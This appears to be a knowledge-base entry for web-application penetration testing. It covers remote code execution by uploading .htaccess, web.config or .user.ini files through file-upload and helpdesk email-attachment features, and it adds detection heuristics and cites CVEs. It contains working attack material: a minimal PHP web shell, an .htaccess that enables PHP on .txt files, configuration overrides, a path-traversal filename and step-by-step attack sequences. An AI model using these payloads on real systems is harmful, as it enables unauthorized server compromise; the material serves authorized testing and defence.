---
agent: webapp
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 63
single_source_claims: 20
uncited_claims: 43
confidence: low
from_proposal: 20261130-095940.json
---

# File Upload RCE via .htaccess and Configuration File Manipulation

Web applications with file upload functionality often fail to block server configuration files like .htaccess (Apache), web.config (IIS), or .user.ini (PHP). By uploading these configuration files to modify directory access rules or execution permissions, attackers can bypass upload restrictions and achieve remote code execution by subsequently uploading and executing script files in previously-protected storage directories.

## When this applies

- File upload features in web applications (authenticated or unauthenticated)
- Ticket systems, helpdesk, and support portals with attachment handling
- Document management and file storage platforms
- Email-based ticket intake systems processing attachments
- Any feature saving user-uploaded files to web-accessible directories
- Apache web servers with AllowOverride enabled
- PHP environments with user.ini support

## Triage signals

- File upload endpoints accepting attachments without visible extension restrictions
- Storage directories under web root (/uploads/, /storage/, /attachments/, /files/, /wp-content/uploads/)
- Apache-based hosting (check Server header or response patterns)
- Ticket systems and support portals with attachment features
- Email addresses accepting attachments (helpdesk@, support@, tickets@)
- URLs to uploaded files follow predictable patterns (timestamp, ticket ID, sequential numbers)

## Investigation path

### Test authenticated upload endpoints

1. **Identify file upload feature** → Locate attachment upload in application (ticket systems, file managers, profile pictures) *(via application exploration)* → Note upload endpoint URL and storage directory patterns [bb55859f8c592326]
2. **Test .htaccess upload** → Create minimal .htaccess file and attempt upload *(via file upload form)*:
   ```apache
   # Test .htaccess
   RemoveHandler .php
   AddType application/x-httpd-php .txt
   ```
   This removes execution restrictions and enables PHP execution on .txt files [bb55859f8c592326]
3. **Verify .htaccess upload** → Check if file was saved and is accessible *(via direct URL request to storage directory)* → Successful save indicates no extension filtering [bb55859f8c592326]
4. **Upload PHP payload** → Upload PHP script with allowed extension or no extension *(via same upload endpoint)*:
   ```php
   <?php system($_GET['cmd']); ?>
   ```
   Save as test.txt or test.php [bb55859f8c592326]
5. **Execute uploaded script** → Request uploaded PHP file URL with command parameter *(via browser or curl)* → If code executes, RCE achieved:
   ```
   https://target.com/storage/ticket123/test.txt?cmd=id
   ```
   [bb55859f8c592326]

### Test unauthenticated email-based intake

1. **Identify helpdesk email address** → Find support or ticket intake email (from website contact info, MX records) *(via website footer, DNS enumeration)* [bb55859f8c592326]
2. **Send email with malicious attachments** → Compose email to helpdesk with .htaccess and PHP file attached *(via email client)* → Include both files in single email:
   - Attachment 1: .htaccess (configuration)
   - Attachment 2: shell.php or shell.txt (payload) [bb55859f8c592326]
3. **Enumerate attachment storage location** → Guess or discover where email attachments are saved *(via common paths: /helpdesk/attachments/, /tickets/files/, /support/uploads/)* → May require ticket ID from auto-reply email [bb55859f8c592326]
4. **Execute uploaded payload** → Request PHP file URL *(via HTTP GET)* → Confirm RCE via email vector [bb55859f8c592326]

### Test for path traversal in upload

1. **Capture upload request** → Intercept file upload in proxy *(via Burp Suite)*
2. **Modify filename with traversal** → Change filename parameter to include ../ sequences:
   ```
   filename="../../../../var/www/html/.htaccess"
   ```
3. **Check if traversal succeeds** → Verify if file lands outside intended directory *(via error messages or subsequent requests)*

### Test alternative configuration files

1. **For IIS/.NET environments** → Test uploading web.config instead of .htaccess:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <configuration>
     <system.webServer>
       <handlers>
         <add name="test" path="*.txt" verb="*" type="System.Web.UI.PageHandlerFactory" />
       </handlers>
     </system.webServer>
   </configuration>
   ```
2. **For PHP environments** → Test .user.ini if PHP-FPM is used:
   ```ini
   auto_prepend_file=shell.txt
   ```

## Common vulnerable patterns

- **No configuration file blocking**: Application validates script extensions (.php, .jsp, .asp) but not server configuration files (.htaccess, web.config) [bb55859f8c592326]
- **Unauthenticated email attachment processing**: Helpdesk systems save email attachments without validating file types from untrusted senders [bb55859f8c592326]
- **Predictable storage URLs**: Uploaded files accessible via guessable paths (ticket IDs, timestamps, sequential numbers) [bb55859f8c592326]
- **Split validation**: Upload form validates extensions client-side but server-side save accepts any file type [bb55859f8c592326]
- **Extension-only filtering**: Blacklist checks .php/.jsp/.asp but misses .htaccess/web.config/.user.ini

## Proof of impact

- **Remote code execution**: Demonstrate command execution via uploaded PHP file showing output of system commands (id, whoami, ls)
- **Web server privilege**: Document effective user (www-data, apache, nginx) and demonstrate file system access
- **Persistence**: Show uploaded .htaccess remains active across application restarts
- **Unauthenticated vector**: Emphasize if RCE achieved via email without any authentication [bb55859f8c592326]

## Detection ideas

**For defenders:**

```heuristic
Monitor file uploads for server configuration file extensions (.htaccess, web.config, .user.ini) being saved to web-accessible directories. Alert on .htaccess creation in upload/storage locations followed by requests to script files in the same directory within short time window. [bb55859f8c592326]
```

```heuristic
Alert on email attachments with extensions .htaccess, .php, .phtml, .php5, web.config being saved to web-accessible directories. Monitor for HTTP requests to recently-created files in helpdesk attachment storage locations. [bb55859f8c592326]
```

```heuristic
Detect PHP script uploads with unusual extensions (.txt, .jpg, .pdf) in directories where .htaccess files were recently created—indicates active exploitation of configuration override attack.
```

**For testing:**

1. Identify upload feature and storage directory
2. Attempt .htaccess upload first
3. If successful, upload PHP payload with allowed extension
4. Request uploaded file URL to execute code
5. Test email-based intake if helpdesk address is known

## Pitfalls

- AllowOverride must be enabled in Apache configuration for .htaccess to take effect; not all servers are vulnerable
- Some hosting providers disable .htaccess processing in specific directories
- File upload may succeed but files may not be web-accessible (stored outside web root)
- Testing on production may leave malicious files; coordinate with program and clean up
- Email-based testing may create support tickets visible to staff; use test accounts and clear communication
- Not all extensions will execute even with .htaccess override; test multiple approaches (.txt, no extension, .jpg)

## Related techniques

- Arbitrary file upload to RCE
- Path traversal via filename manipulation
- Polyglot files (PHP+JPG, PHP+PDF)
- Null byte injection in filenames (legacy PHP)
- Extension blacklist bypass (.php5, .phtml, .phar)

## Takeaways

- On any file upload feature, always test uploading .htaccess files first—if accepted, you can modify directory execution rules to bypass upload restrictions and enable script execution in the storage directory [bb55859f8c592326]
- After successfully uploading .htaccess, test whether Apache configuration files are accepted—.htaccess upload is a force multiplier that can turn a restricted upload into RCE [bb55859f8c592326]
- Email-based ticket intake systems are high-value targets: they process attachments from unauthenticated sources and may have weaker validation than authenticated upload endpoints; test helpdesk email addresses with .htaccess and PHP attachments [bb55859f8c592326]
- File upload validation must happen at save time, not just display time; test whether the server actually validates file types or just trusts client-provided MIME types and extensions [bb55859f8c592326]
- After successful file upload, enumerate possible URL paths to the uploaded file: /storage/, /uploads/, /attachments/, /files/, often with predictable naming like ticket ID or timestamp [bb55859f8c592326]
- Service desk and support ticket features often have weaker security controls than core application features—prioritize testing attachment handling in these flows [bb55859f8c592326]
- When testing file upload on Apache, create .htaccess that both removes handler restrictions AND adds PHP execution to safe extensions like .txt—this bypasses both server-side filters and simplifies payload upload [bb55859f8c592326]

## Real-world cases

- **LMS (Lan Management System) CVE-2026-127142**: Authenticated users could upload .htaccess and PHP files via service ticket attachments; .htaccess removed execution restrictions on storage directory, enabling RCE via uploaded PHP scripts. Disclosed by Robert Jaroszuk from Nordasys. [bb55859f8c592326]
- **LMS CVE-2026-129961**: Unauthenticated RCE via email attachments to helpdesk—email processing accepted .htaccess and PHP file attachments without validation, enabling remote code execution through ticket intake without authentication. [bb55859f8c592326]

## Sources

- [bb55859f8c592326](https://cert.pl/en/posts/2026/11/CVE-2026-127142/)